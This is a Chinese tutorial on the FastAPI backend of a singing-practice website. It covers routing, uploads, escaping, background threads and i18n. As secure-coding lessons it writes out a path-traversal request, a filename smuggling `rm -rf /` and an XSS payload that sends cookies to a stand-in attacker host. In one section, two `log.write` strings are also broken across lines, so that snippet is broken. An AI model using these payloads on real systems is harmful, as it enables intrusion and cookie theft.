# 第 1 讲：后端——FastAPI 和 app.py

> 目标：读完以后，你能打开 `网站/app.py`，看懂任何一个网址对应的函数在做什么；知道参数从哪来、返回值怎么变成浏览器看到的东西；知道为什么有的函数是 `async def`、有的是 `def`；能照着本讲最后的清单，自己加一个新网址。
>
> 先读第 0 讲（请求、响应、状态码、一次上传的流程）。本讲的例子都是 `app.py` 里真的代码，有的删了几行，用 `…` 表示。

---

## 一、先写一个最小的 FastAPI 程序

在任意文件夹里建一个 `hello.py`：

```python
from fastapi import FastAPI

app = FastAPI()


@app.get("/")
def home():
    return {"message": "你好"}


@app.get("/hello/{name}")
def hello(name: str, times: int = 1):
    return {"message": "你好，" + name * times}
```

在这个文件夹里运行（要先 `pip install fastapi uvicorn`）：

```
python -m uvicorn hello:app --port 8000 --reload
```

浏览器打开：

| 网址 | 看到 |
|---|---|
| `http://127.0.0.1:8000/` | `{"message":"你好"}` |
| `http://127.0.0.1:8000/hello/小明` | `{"message":"你好，小明"}` |
| `http://127.0.0.1:8000/hello/小明?times=3` | `{"message":"你好，小明小明小明"}` |
| `http://127.0.0.1:8000/hello/小明?times=abc` | 422 错误：`times` 应该是整数 |
| `http://127.0.0.1:8000/bye` | 404 `{"detail":"Not Found"}` |

这十几行里已经有 FastAPI 的全部核心：

1. `app = FastAPI()`：一个"网站对象"，所有网址都登记在它上面。
2. `@app.get("/hello/{name}")`：**装饰器**，意思是"GET 这个路径时，调用下面这个函数"。`{name}` 是路径里的一个可变部分。
3. 函数的参数：FastAPI 看参数名和类型，自动去请求里找值——`name` 在路径里有，就从路径拿；`times` 路径里没有，就从查询参数（`?times=3`）拿；写了 `int`，就自动把字符串 `"3"` 转成数字 3，转不了就回 422。
4. 返回一个字典：FastAPI 自动变成 JSON，加上 `Content-Type: application/json`。
5. `--reload`：改了 `hello.py` 保存，自动重启。开发时很方便（服务器上不加）。

`app.py` 有两千多行、23 个网址，但每一个都是这个模式。下面一块一块看。

## 二、app.py 的全貌

从上往下，`app.py` 分成这几块：

| 部分 | 内容 | 例子 |
|---|---|---|
| 设置 | 路径、上限、环境变量 | `DATA`、`MAX_MB = 40`、`QUEUE_MAX`、`OCR_BASE_URL` |
| 网站对象和中间件 | `app = FastAPI(…)`，每个请求先经过的 `ensure_sid` | 第七节 |
| 共用小函数 | 读写 `job.json`、找谱子文件 | `job_dir`、`read_job`、`write_job`、`score_path` |
| 后台干活 | 排队、跑分析、识谱、AI 示范请求、加进同一首歌的练习记录、和以前比 | `enqueue`、`run_job`、`_run_ocr`、`svs_request`、`join_group`、`progress_review` |
| 启动 | 起清理线程、把没做完的重新排队 | `startup()` |
| 页面外壳 | `page()` 套 HTML 头尾（样式引用 `static/site.css`）、出错页 | `page`、`http_error` |
| 网址（路由） | 23 个 `@app.get` / `@app.post` | 下表 |

全部网址：

| 方法 | 路径 | 函数 | 返回 | 干什么 |
|---|---|---|---|---|
| GET | `/` | `index` | 网页 | 首页 |
| POST | `/upload` | `upload` | 303 | 上传录音（和谱子） |
| GET | `/job/{jid}` | `job_page` | 网页 | 结果页（或进度页、选声部页、出错页） |
| GET | `/job/{jid}/progress` | `job_progress` | JSON | 进度条用 |
| POST | `/job/{jid}/part` | `job_part` | 303 | 合唱谱选好声部 |
| POST | `/job/{jid}/add` | `job_add` | 303 | 结果页上再交一段（唱谱 + 唱词） |
| GET | `/job/{jid}/svs` | `job_svs` | JSON | AI 示范好了没 |
| POST | `/job/{jid}/svs_pick` | `job_svs_pick` | JSON | 记一下大家选了哪个 AI 声音 |
| GET | `/job/{jid}/demo/{which}` | `job_demo` | MP3 | AI 示范 |
| GET | `/job/{jid}/audio` | `job_audio` | MP3 | 自己的录音 |
| GET | `/job/{jid}/file/{name}` | `job_file` | 图片等 | 音高曲线图、谱子图片 |
| GET | `/job/{jid}/edit` | `job_edit` | 网页 | 改正谱子错误（编辑器） |
| POST | `/job/{jid}/score` | `job_save_score` | JSON | 编辑器保存 |
| POST | `/job/{jid}/feedback` | `job_feedback` | 303 | 提交反馈 |
| GET | `/job/{jid}/report.pdf` | `job_report_pdf` | PDF | 下载报告 |
| POST | `/job/{jid}/claim` | `job_claim` | 303 | 旧结果"记到我的历史" |
| POST | `/job/{jid}/delete` | `job_delete` | 网页 | 删除结果 |
| POST | `/job/{jid}/confirm` | `job_confirm` | 网页 | 旧的"核对谱子"页（已不用，留着兼容） |
| GET | `/me` | `my_history` | 网页 | 我的历史 |
| POST | `/me/name` | `my_name` | 303 | 给自己起名字 |
| GET | `/compare` | `compare` | 网页 | 两次对比 |
| GET | `/svs_demo` | `svs_demo` | 303 | AI 声音试听页 |
| GET | `/favicon.ico` | `favicon` | 图标 | 浏览器标签上的小图标 |
| — | `/static/…` | （`StaticFiles`） | 文件 | Vue、简谱组件等 JS 文件 |

规律：**GET 的要么是网页，要么是文件，要么是 JSON；POST 的做完事以后要么 303 跳回某个网页（表单提交），要么回 JSON（页面里的 JavaScript 发的）。**

## 三、路由和路径参数

```python
@app.get("/job/{jid}/demo/{which}")
def job_demo(jid: str, which: str):
    """AI 示范的 MP3（fixed = 固定的 AI 歌手，clone = 克隆本人的声音）"""
    d = job_dir(jid)
    if not re.fullmatch(r"[a-z_]{2,18}", which):
        raise HTTPException(404, "没有这个文件")
    p = os.path.join(d, f"demo_{which}.mp3")
    if not os.path.exists(p):
        raise HTTPException(404, "还没有生成")
    return FileResponse(p, media_type="audio/mpeg")
```

`/job/25c2…/demo/clone_lyr` → `jid = "25c2…"`、`which = "clone_lyr"` → 返回 `demo_clone_lyr.mp3`。

### 为什么一定要先检查参数的样子

路径参数是用户**随便能改**的。如果不检查，直接拼进文件路径：

```python
p = os.path.join(JOBS, jid, f"demo_{which}.mp3")      # 危险写法
```

有人请求 `/job/..%2F..%2F..%2Fetc/demo/x`，`jid` 解码后是 `../../../etc`，路径就跑到结果文件夹外面去了。这叫**路径穿越**，是网站最常见的漏洞之一。所以所有带 `jid` 的函数第一行都是 `job_dir(jid)`：

```python
def job_dir(jid):
    if not re.fullmatch(r"[0-9a-f]{32}", jid):        # 必须正好是 32 个 0-9a-f
        raise HTTPException(404, "没有这个结果")
    d = os.path.join(JOBS, jid)
    if not os.path.isdir(d):
        raise HTTPException(404, "没有这个结果（可能已经过期删除了）")
    return d
```

`re.fullmatch` 要求**整个**字符串都符合（`re.match` 只看开头，`re.search` 只要中间有一段符合，都不够严）。`which` 同理只许小写字母和下划线；`job_file` 只许 `[\w\-.]+\.(png|md|csv|txt)`，而且专门排除了 `job.json`、`log.txt`（里面有不该给别人看的东西）。

**原则：用户给的任何东西，先按"白名单"检查样子，再用。** 不要想"有哪些坏输入要挡"（黑名单永远列不全），而是规定"只有这种样子的才收"。

### HTTPException：中途放弃

`raise HTTPException(404, "没有这个文件")` 的意思是"这个请求到此为止，回 404"。它是一个异常，所以不管在函数多深的地方抛出，都会一路跳出去，下面的代码都不执行。FastAPI 接住它，交给我们写的出错页（第八节）。

## 四、查询参数

```python
@app.get("/compare", response_class=HTMLResponse)
def compare(a: str = "", b: str = ""):
    xa, xb = _job_summary(a), _job_summary(b)
    if not xa or not xb:
        raise HTTPException(404, "没有这两次结果")
    …
```

`/compare?a=25c2…&b=d9cc…` → `a="25c2…"`、`b="d9cc…"`。参数名后面写了默认值 `= ""`，所以不带 `?a=` 也不会报错，只是空字符串；`_job_summary("")` 里面会调用 `job_dir("")`，格式不对，返回 None，于是 404。

**路径参数 vs 查询参数怎么选**：标识"是哪个东西"的放路径（`/job/<编号>`）；"怎么看"的选项放查询参数（`?a=…&b=…`、`?times=3`）。

## 五、表单和文件

第 0 讲看过浏览器发来的 multipart 正文。服务器这边：

```python
@app.post("/job/{jid}/add")
async def job_add(jid: str, request: Request, file: UploadFile = File(None), kind: str = Form("")):
```

| 参数 | 从哪来 |
|---|---|
| `jid: str` | 路径 `{jid}` |
| `request: Request` | 写了这个类型，FastAPI 就把整个请求对象给你（拿 cookie、`request.state.sid`、原始正文用） |
| `file: UploadFile = File(None)` | 表单里 `name="file"` 的文件；`None` 表示没传也不报错，我们自己检查 |
| `kind: str = Form("")` | 表单里 `name="kind"` 的文字；没有就是空字符串 |

对应的 HTML（`add_card()` 拼的，精简后）：

```html
<form method="post" action="/job/25c2…/add" enctype="multipart/form-data">
  <label class="chip on"><input type="radio" name="kind" value="solfege" checked>唱谱（哆来咪）</label>
  <label class="chip"><input type="radio" name="kind" value="lyrics">唱词（歌词）</label>
  <input type="file" name="file" accept="audio/*,…" required>
  <button type="submit">上传并分析</button>
</form>
```

两个单选框的 `name` 都是 `kind`，选哪个就交哪个的 `value`；默认选中和这一次一样的那种。

### 必填参数和"友好的报错"

`upload()` 的 `file: UploadFile = File(...)` 是必填。没选文件就提交，FastAPI 会在调用函数**之前**就回 422 和一段英文 JSON。普通用户看不懂，所以我们接管了这种错误：

```python
@app.exception_handler(RequestValidationError)
async def form_error(request: Request, exc: RequestValidationError):
    missing = [str(e.get("loc", ["", ""])[-1]) for e in exc.errors()]
    msg = "请先选择录音文件" if "file" in missing else "表单没有填完整，请返回检查"
    return page("出错了", f'<div class="card"><div class="status err">{msg}</div>…', status=400)
```

`job_add` 干脆写成 `File(None)`，在函数里自己检查（`audio_ext()` 第一行），报错文字完全自己定。

### 文件到底是不是录音

```python
def audio_ext(file):
    """录音的扩展名。有的手机传上来的文件名没有扩展名，或者扩展名不常见：先看文件类型，最后用 ffprobe 检查里面有没有声音"""
    if not file or not file.filename:
        raise HTTPException(400, "请先选择录音文件")
    ext = os.path.splitext(file.filename or "")[1].lower()             # "新录音 12.m4a" → ".m4a"
    ctype = (file.content_type or "").split(";")[0].strip().lower()    # "audio/x-m4a"
    if ext not in ALLOWED:
        if ctype in AUDIO_TYPES:
            ext = AUDIO_TYPES[ctype]                                   # 名字没扩展名，但类型说是 m4a
        elif ctype.startswith(("audio/", "video/")) or not ext or ctype in ("", "application/octet-stream"):
            ext = ".audio"                                             # 说不清楚：先收下，等 ffprobe 判断
        else:
            raise HTTPException(400, f"这不像是录音文件（{ext}）……")
    return ext
```

这段代码是被真实用户"教"出来的：iPhone 有时传 `.caf`、`.qta`；有的安卓录音机文件名没有扩展名，类型写 `application/octet-stream`；微信里选的文件名字是一串数字。文件名和类型都是浏览器**自己说的**，可以是错的、也可以是假的，所以存下来以后还要 `has_audio()` 用 `ffprobe` 真的打开看一眼：

```python
def has_audio(path):
    out = subprocess.run(["ffprobe", "-v", "error", "-select_streams", "a", "-show_entries", "stream=codec_type",
                          "-of", "csv=p=0", path], capture_output=True, text=True, timeout=30)
    return "audio" in out.stdout
```

注意 `subprocess.run` 用的是**列表**而不是一整条字符串。文件路径里有空格、引号、`;` 都没关系，不会被当成命令的一部分。千万不要写 `subprocess.run(f"ffprobe {path}", shell=True)`——如果文件名是 `a.m4a; rm -rf /`，后果你可以想象。

## 六、返回什么

一个函数可以返回这几种东西：

| 返回 | 浏览器收到 | 例子 |
|---|---|---|
| 字典 / 列表 | JSON，`200` | `job_progress`、`job_svs` |
| `HTMLResponse(文字)` | 网页 | `page()` 返回的就是它 |
| `RedirectResponse(网址, status_code=303)` | 跳转 | 上传、反馈、选声部之后 |
| `FileResponse(路径)` | 文件（自动按扩展名或 `media_type` 设类型） | 录音、AI 示范、图片、PDF |
| `JSONResponse(字典, status_code=409)` | JSON，但状态码自己定 | `job_save_score` 报错时 |
| `raise HTTPException(…)` | 出错页 | 到处 |

`job_save_score` 是给编辑器（JavaScript）用的，所以成功、失败都回 JSON，让页面自己决定怎么显示：

```python
@app.post("/job/{jid}/score")
async def job_save_score(jid: str, request: Request):
    d = job_dir(jid)
    job = read_job(jid)
    if job.get("status") not in ("done", "error"):
        return JSONResponse({"ok": False, "error": "现在正在分析，请分析完再改"}, status_code=409)
    try:
        data, err = score_edit.clean(await request.json())     # 正文是 JSON：编辑器发来的整份谱子
    except ValueError:
        data, err = None, "数据格式不对"
    if err:
        return JSONResponse({"ok": False, "error": err}, status_code=400)
    …                                                           # 写谱子、作废旧结果、重新排队
    return {"ok": True, "url": f"/job/{jid}"}
```

编辑器那边（`editor.js` 的 `submit()`）：

```javascript
async submit() {
  this.saving = true; this.msg = "正在保存……";
  try {
    const r = await fetch("/job/" + this.jid + "/score", {method: "POST", headers: {"Content-Type": "application/json"},
                                                         body: JSON.stringify(this.score)});
    const j = await r.json();
    if (!r.ok || !j.ok) { this.msg = j.error || "保存没有成功，请再试一次。"; this.saving = false; return; }
    location.href = j.url;                       // 成功：跳回结果页（会显示"正在分析"）
  } catch (err) { this.msg = "网络出了问题，没有保存成功，请再试一次。"; this.saving = false; }
},
```

`r.ok` 是"状态码在 200–299 之间"。409、400 时 `r.ok` 是假，但正文里仍然有我们写的 `error`，直接显示给用户。`catch` 接的是根本没连上服务器（断网）的情况。

这里没用表单，而是 `await request.json()` 直接读正文。**表单适合"人填几个框"；JSON 适合"程序之间传一整块结构化数据"**（一份谱子有几十个小节、每个小节有若干音和歌词，用表单字段根本表示不了）。

`score_edit.clean()` 是把关的：小节数、每个音的写法、拍数加起来对不对，全部检查一遍才写盘。**JavaScript 那边已经检查过也不算**——任何人都可以绕过网页，直接用 curl 往这个网址发任何东西。服务器只相信自己检查过的。

### `response_class=HTMLResponse` 是什么

```python
@app.get("/", response_class=HTMLResponse)
def index(request: Request):
```

它只是告诉 FastAPI"这个网址返回网页"（以前用来生成接口文档）。真正起作用的是函数返回了 `page(…)`，而 `page()` 返回的就是一个 `HTMLResponse`：

```python
def page(title, body, refresh=None, status=200, hero=None):
    meta = f'<meta http-equiv="refresh" content="{refresh}">' if refresh else ""
    top = (f'<div class="top{"" if hero else " slim"}">…标志 + 视唱练习…</div>')   # 每页顶上的横条（第 2 讲）
    return HTMLResponse(f"""<!doctype html><html lang="zh-CN"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">{meta}<title>{html.escape(title)}</title>
<link rel="stylesheet" href="{static_url("site.css")}"></head><body>{top}<div class="wrap">{body}</div></body></html>""", status_code=status)
```

所有页面共用这一个外壳：同样的样式、同样的手机适配（`viewport` 那行让手机按屏幕宽度排版，不缩成一小块）。改全站样式只改 `static/site.css` 这一个文件，复制到服务器、刷新就生效，不用重启（第九节讲为什么）。2026-10-15 以前样式是 `app.py` 里的一个 `CSS` 字符串、每页都塞一份，第 2 讲第二、七节讲为什么搬出来。

## 七、`def` 还是 `async def`

你会发现有的路由是 `def`，有的是 `async def`。规则：

- 函数里要 **`await`** 东西（读上传的文件 `await file.read()`、读正文 `await request.json()`），就必须 `async def`。
- 其他的写 `def`。FastAPI 会把 `def` 函数放到一个线程池里执行，一个慢了不影响别人。

**危险的是 `async def` 里做慢事**。`async def` 的函数跑在"事件循环"里——uvicorn 只有一个这样的循环，靠"大家轮流、每人一小会儿"服务所有请求。如果你在 `async def` 里调用 `time.sleep(10)` 或者 `subprocess.run(分析程序)`，整个网站 10 秒钟谁都不理。

所以 `upload()` 虽然是 `async def`（要 `await` 读文件），但最慢的分析不在里面做，而是 `enqueue()` 交给后台线程池，自己马上返回。`has_audio()` 调 `ffprobe` 也是同步的，好在它不到一秒；如果以后变慢，就应该改成 `await asyncio.to_thread(has_audio, path)`。

## 八、中间件和出错页

### 中间件：每个请求都先过这里

第 0 讲看过 `ensure_sid`（给每个浏览器发 cookie）。中间件的样子总是这样：

```python
@app.middleware("http")
async def 名字(request: Request, call_next):
    …请求进来之前做的事…
    response = await call_next(request)      # 交给后面真正的路由函数
    …回答出去之前做的事…
    return response
```

适合放中间件的：每个请求都要做、和具体网址无关的事——认人、记日志、加安全相关的响应头、统计耗时，还有**定语言**（2026-10-23 起，`ensure_sid` 里多了一行）：

```python
    i18n.LANG.set(i18n.pick(request.cookies.get(i18n.COOKIE), request.headers.get("accept-language")))
```

`LANG` 是一个 `contextvars.ContextVar`：像一个全局变量，但每个请求看到的是自己那一份。为什么不把语言一路当参数传下去？因为用到它的地方太多了——几百个拼文字的地方、几十个函数，层层加参数没法维护。FastAPI 在线程池里跑 `def` 路由时会把这份"上下文"带过去，后台线程（`run_job`）里则是默认的中文（日志、写给模型的提示词本来就该是中文）。

### 出错页

```python
@app.exception_handler(StarletteHTTPException)
async def http_error(request: Request, exc: StarletteHTTPException):
    msg = exc.detail if isinstance(exc.detail, str) and re.search(r"[一-鿿]", exc.detail) else {
        404: "没有这个页面", 405: "不支持这种访问方式", 413: "文件太大了"}.get(exc.status_code, "出错了")
    return page("出错了", f'<div class="card"><div class="status err">{html.escape(msg)}</div>'
                       f'<p><a class="btn gray" href="javascript:history.back()">返回上一页</a> '
                       f'<a class="btn" href="/">回到首页</a></p></div>', status=exc.status_code)
```

所有 `raise HTTPException(...)` 最后都到这里，变成一个带"返回上一页""回到首页"按钮的中文页面。`re.search(r"[一-鿿]", …)` 是判断"有没有汉字"：我们自己写的报错都是中文，直接显示；FastAPI 自带的英文报错（比如访问了不存在的网址，detail 是 "Not Found"）换成中文。

**有了英文版以后（10-23）**，这里改成：detail 不是框架自带的那句（`HTTPStatus(404).phrase` 就是 "Not Found"）就当成给人看的话，经 `T(detail)` 按当前语言显示；带数字的报错在 `raise` 的地方就翻好（`raise HTTPException(413, T("录音文件是空的，或者超过了 {mb} MB", mb=MAX_MB))`），因为对照表按整句找，填了数字的句子找不到。原来"有没有汉字"的判断不能用了：翻成英文的报错没有汉字，会被当成框架的报错换掉。

## 九、静态文件和浏览器缓存

```python
app.mount("/static", StaticFiles(directory=os.path.join(HERE, "static"), html=True), name="static")
```

`/static/` 开头的网址不走路由函数，直接把 `网站/static/` 里的文件发出去：`vue.global.prod.js`、`jianpu.js`、`scoreview.js`……

浏览器会**缓存** JS 文件：第二次打开页面时直接用存着的旧文件，不再下载。好处是快；坏处是我们更新了 `scoreview.js`，用户看到的还是旧的。解决办法是在网址后面加一个"版本号"：

```python
def static_url(name):
    """/static/文件?v=修改时间：程序更新后浏览器一定会重新下载，不用旧的缓存"""
    f = os.path.join(HERE, "static", name)
    return f"/static/{name}?v={int(os.path.getmtime(f)) if os.path.exists(f) else 0}"
```

页面里写的是 `<script src="/static/scoreview.js?v=1792047853">`。文件一改，修改时间变了，网址就变了，浏览器认为是新文件，重新下载。`?v=` 对服务器来说没有意义（`StaticFiles` 忽略它），只是骗过浏览器的缓存。

## 十、后台线程：排队和"做到一半网站重启了怎么办"

```python
ANALYZE_WORKERS = int(os.environ.get("ANALYZE_WORKERS", "6"))
pool = ThreadPoolExecutor(max_workers=ANALYZE_WORKERS)
ocr_pool = ThreadPoolExecutor(max_workers=OCR_JOBS)
lock = threading.Lock()
queue_order = []          # 排队中的任务编号
ocr_waiting = set()       # 已交给识谱、还没识完的任务编号
```

- 两个线程池：分析（主要用 CPU，同时 6 段）和识谱（主要等显卡上的大模型，同时 4 份）分开，识谱多的时候不会把分析的位置占满。
- `queue_order` 只用来回答"前面还有几个"，真正的排队由线程池自己做。
- 所有改 `queue_order`、`ocr_waiting`、`job.json` 的地方都在 `with lock:` 里。

### 为什么不用别的

做后台任务，常见的还有 FastAPI 自带的 `BackgroundTasks`、专门的任务队列 Celery + Redis。我们没用：

- `BackgroundTasks` 没有"最多同时几个"的限制，一下子来 50 个上传就同时跑 50 个分析，服务器直接卡死。
- Celery 要多装 Redis、多开一个进程、多一套配置。我们一台机器、一天几十次，线程池完全够用。
- 我们的"任务状态"存在每个结果的 `job.json` 里，重启后 `startup()` 扫一遍就能恢复（第 0 讲）。这正是 Celery 这类工具要解决的核心问题，我们用一个文件夹就解决了。

**选工具的原则：先用最简单的、自己完全看得懂的；真的不够用了再换。**

### 线程里的异常要自己接住

```python
                try:  # 简评写不出来不影响结果，详细数据照样有
                    import summary
                    summary.write_summary(d, score, OCR_BASE_URL, OCR_MODEL, ocr_key())
                except Exception as e:                       # noqa: BLE001
                    log.write(f"\n简评没有写成：{e}\n")
```

后台线程里抛出没接住的异常，不会显示在任何地方，任务就那样悄悄停了，`job.json` 永远停在 `running`。所以 `run_job` 整个包在 `try … except` 里，失败了写 `status="error"`；"锦上添花"的步骤（总评、配对、合成点评、AI 示范请求）各自再包一层，失败了只记日志，不影响主结果。**分清"必须成功的"和"可以失败的"**，是写后台程序的基本功。

## 十一、拼 HTML：f-string、转义和注入

`app.py` 没有用模板引擎（Jinja2 之类），页面都是 f-string 拼的。好处是简单、一个文件里全看得到；代价是**每一处用户给的文字都要自己转义**。

### 不转义会怎样

历史页上显示用户起的名字。如果写成：

```python
body = f"<h1>{name}的历史</h1>"                       # 危险写法
```

有人把名字起成 `<script>fetch('https://坏人.com/?c='+document.cookie)</script>`，那么任何打开这一页的浏览器都会执行这段脚本。这叫 **XSS（跨站脚本）**。正确的写法：

```python
name = html.escape(rec.get("name") or "")             # < 变成 &lt;  > 变成 &gt;  " 变成 &quot;  & 变成 &amp;
body = f"""<h1>{name + "的" if name else "我的"}历史</h1>"""
```

转义以后，浏览器把它当普通文字显示出来，不执行。`app.py` 里有二十多处 `html.escape`，`summary.py`、`history.py` 里也有（`summary.py` 里写成 `e = html.escape` 再用 `e(…)`）：文件名、曲名、昵称、反馈内容、大模型写的总评、识谱出来的标题（谱子图片里的字也是"用户给的"）……凡是不是我们自己写死的文字，都要过一遍。

保存名字时还多做了一步（`history.set_name`）：

```python
rec["name"] = re.sub(r"[\r\n<>]", "", name or "").strip()[:20]     # 去掉换行和尖括号，最多 20 个字
```

**进来时清洗，出去时转义**，两道关。

### 把数据放进 `<script>` 里

结果页要把谱子数据交给 Vue：

```python
f'<script>window.SCORE_VIEW = {js_data(view)};</script>'

def js_data(obj):
    """放进 <script> 里的 JSON（防止内容里的 </script> 提前结束脚本）"""
    return json.dumps(obj, ensure_ascii=False).replace("</", "<\\/")
```

`json.dumps` 已经把引号等都处理好了，为什么还要替换 `</`？因为浏览器解析 HTML 时，一看到 `</script>` 就认为脚本结束了——它不管这串字是不是在 JavaScript 的字符串里。歌词里如果有 `</script>`（识谱认错、或者有人故意改谱子），页面就会被截断，后面的部分被当成 HTML 执行。`<\/` 在 JavaScript 字符串里和 `</` 完全一样，但浏览器不会误认。

### 什么时候该换模板引擎

页面再多一倍、或者有人专门做前端设计时，换 Jinja2 会更好：HTML 和 Python 分开放，默认自动转义（忘了写 `escape` 也安全）。现在的规模，f-string 加纪律够用。

## 十一点五、中英文：T("中文") 和对照表（2026-10-23）

网站加英文时用的是最常见的办法（gettext 的路子）：**程序里照旧写中文，把要给人看的每一句包进 `T()`**：

```python
f'<button class="btn">{T("上传并分析")}</button>'
T("交过 {n} 次 · 最近 {d}", n=n, d=time.strftime("%m-%d", time.localtime(c)))
```

- `i18n.py` 的 `T(s, **kw)`：当前是中文就原样返回；是英文就去 `i18n_en.py` 的 `EN` 表里按**整句中文**找英文，找不到还是中文（不报错，测试会查出来）。有 `kw` 就 `str.format` 填进去——中英文各自把 `{n}` 放在合适的位置，英文语序和中文不一样也没关系。
- 单复数：英文值写成一对 `("1 try", "{n} tries")`，`T` 按 `n` 选。中文不用。
- 程序**拼出来**的句子（指标框"38 个音里有 35 个唱准了"）没法整句当钥匙，用 `i18n.tr(s)`：先查整句，再试 `i18n_en.PATTERNS` 里的正则（"(\d+) 个音里有 (\d+) 个唱准了" → "{2} of {1} notes in tune"）。
- Python 3.12 起 f-string 里可以直接写同样的引号（PEP 701），`f"…{T("中文")}…"` 不用再转来转去；这也是为什么检查语法要用 3.13，而不是本机老的 3.11。
- 哪些**不翻**：歌名、歌词、用户自己写的东西（名字、反馈）、日志、给模型的提示词。
- 维护规矩：**改了页面上的中文，同一句要在 `i18n_en.py` 里有英文**；`测试/test_i18n.py` 用语法树把程序里所有 `T("…")` 找出来，对照表里没有就失败（CI 里也跑）。

为什么不在最后把整页 HTML 里的中文"查找替换"成英文？那样改动最少，但一句话里夹着 `<b>`、`<a>` 时会被拆成几段，各段分开翻，英文语序就乱了；歌名、歌词里的字也可能被误换。包 `T()` 是在"这句话是什么意思"最清楚的地方翻，每句带着自己的标签整句翻。

## 十二、实例：从头加一个功能——"同一首歌再交一段"

这是 2026-10-15 一天里做出来、又改了四次的功能（开发过程记录 7.33–7.36）。正好完整走一遍"加一个功能要动哪些地方"，也看看需求变了时代码怎么跟着变。

**最后定下来的需求**：大家先用网站自己练，练到够好了再交给老师。同一个人、同一首歌可以交很多次，唱谱、唱词一视同仁。第 1 次只有单独报告；第 k 次（k ≥ 2）有两份：这一次的单独报告，加一份"和前 k−1 次比"的对比报告，交的时候写好、以后不改。交了 n 次一共 2n−1 份报告。

### ① 先想清楚数据怎么存

不改已有的结构。每一次还是一个普通的结果文件夹（分析、AI 示范、PDF、历史都照常工作，一行不用改），只多几样东西：

| 东西 | 在哪 | 意思 |
|---|---|---|
| `join_to` | 新交的那次的 `job.json` | "我想加进那一次所在的组"（分析完、确认是同一首歌之前） |
| `join_auto` | 同上 | 是首页上传时程序自己找到的（对不上就不提示） |
| `group` | 组里每一次的 `job.json` | 组编号（第一次的结果编号） |
| `groups/<组编号>.json` | 数据目录 | 组里有哪几次：`{"jobs": [编号, …]}` |
| `mismatch` | 新交的那次 | 对不上谱子，没加进去 |
| `progress.json` | 第 k 次的结果文件夹 | 这一次和前面几次比的报告 |

**新功能尽量"加东西"而不是"改结构"**——加的东西没有时，旧代码当它不存在，照样能跑。

### ② 页面上怎么触发

两条路：

- 结果页最后的卡片"同一首歌再交一段录音"（`add_card()`）：选唱谱 / 唱词，传录音，表单交到 `/job/<这次的编号>/add`。
- 首页正常上传：分析完以后程序看这个浏览器以前有没有交过同一首歌（`auto_join()`），有就自动加进去。首页顶上的"继续练习"（`practice_list()`）列出练过的歌，点了直接到"再交一段"。

### ③ 加一个路由接收它

```python
@app.post("/job/{jid}/add")
async def job_add(jid: str, request: Request, file: UploadFile = File(None), kind: str = Form("")):
    bd = job_dir(jid)                                         # 编号格式、文件夹存在
    base = read_job(jid)
    if base.get("status") != "done":
        raise HTTPException(409, "这次还没有分析完，请分析完再交")
    sp = score_path(jid, base)
    if not sp or not os.path.exists(sp):
        raise HTTPException(400, "这次没有谱子，不能再交；请回首页上传")
    …                                                         # 硬盘、排队长度：和 upload() 一样的检查
    ext = audio_ext(file)                                     # 和 upload() 共用
    kind = "lyrics" if kind == "lyrics" else "solfege"        # 白名单：只认这两个值
    nid = uuid.uuid4().hex
    …                                                         # 存录音、ffprobe 检查
    fields = dict(id=nid, created=time.time(), file="input" + ext, owner=sid, kind=kind, join_to=jid, added_from=jid, …)
    if base.get("custom_score"):                              # 识谱来的谱子：从识谱结果重新生成整首
        …
    else:
        fields.update(score=base.get("score"))                # 谱库的：用同一首
    write_job(nid, **fields)
    history.add(DATA, sid, nid)
    enqueue(nid)
    return RedirectResponse(f"/job/{nid}", status_code=303)
```

注意 `kind = "lyrics" if kind == "lyrics" else "solfege"`：单选框的值也是用户能改的（F12 里改一下 `value` 就行），所以收到什么都只落到两个合法值之一。

还有一个顺手的整理：`upload()` 里原来有一大段"判断是不是录音"的代码，现在 `job_add()` 也要用。把它提出来成为 `audio_ext()`，两处都调用。**同样的代码出现第二次时，就该提成函数了**——否则以后改了一处、忘了另一处。

### ④ 分析完以后做什么：接进 `run_job`

```python
            try:
                auto_join(jid)                        # 首页上传的：以前交过同一首歌吗？有就记下 join_to
                join_group(jid, log)                  # 有 join_to：核对是不是同一首歌，是就加进组
            except Exception as e:                    # noqa: BLE001
                log.write(f"
加进练习记录没有成功：{e}
")
            if ocr_enabled():
                …
                try:  # 同一首歌以前交过：和以前比
                    progress_review(jid, score, log)
                except Exception as e:                # noqa: BLE001
                    log.write(f"
和以前比的点评没有写成：{e}
")
```

加组、写对比都是"可以失败的"，所以各自包 `try`：失败了，这一次的单独报告照样有。

`join_group` 本身很短：

```python
def join_group(jid, log):
    job = read_job(jid)
    ref = job.get("join_to")
    …
    if not same_song(jid, ref):
        if job.get("join_auto"):                             # 首页上传、自动找的：对不上就当新的一首，不提示
            write_job(jid, join_to=None, join_auto=None)
        else:
            write_job(jid, join_to=None, mismatch=ref)
        return
    gid = group_add(ref, jid)
    write_job(jid, join_to=None, join_auto=None, mismatch=None)
```

`group_add` 改 `groups/<组编号>.json` 时用的是另一把锁 `group_lock`，不是 `lock`。一是不让所有改 `job.json` 的线程都去等组文件；二是防以后改错：它改完组文件还要调用 `write_job`，而 `write_job` 里会去拿 `lock`。现在这两次调用在 `with group_lock:` 外面，没问题；可要是哪天有人把它们挪进锁里、而锁又是同一把 `lock`，`threading.Lock()` 不可重入——同一个线程拿着它再去拿一次，会永远等下去。**两把锁各管一件事，不嵌套**，就不会把自己锁死。

### ⑤ "是不是同一首歌"：先量，再定规则

这个判断不能拍脑袋。先在 node3 上拿真实录音对着**错误的**谱子分析，量出来：

| 录音 | 谱子 | 唱准的比例 | 没测到的比例 |
|---|---|---|---|
| 快嘴练习 | 快嘴练习 | 94%、98% | 4%、3% |
| 主我邀请你 | 主我邀请你 | 97% | 2% |
| 快嘴练习 | 主我邀请你 | 48% | 20% |
| 主我邀请你（唱谱） | 快嘴练习 | 47% | 15% |
| 主我邀请你（唱词） | 快嘴练习 | 46% | 34% |

两组差得很开，于是规则定在中间：

```python
def same_song(jid, pid):
    pct, miss = match_stats(os.path.join(JOBS, jid))
    if pct is None:
        return False
    ppct, _ = match_stats(os.path.join(JOBS, pid))
    return not (pct < 0.65 and (miss > 0.12 or (ppct is not None and ppct - pct >= 0.30)))
```

唱得很不准的人也可能落进"对不上"，所以结果照样保留，页面上只是提示。**用数据定门槛，并且想好判断错了的后果，让后果不严重。**

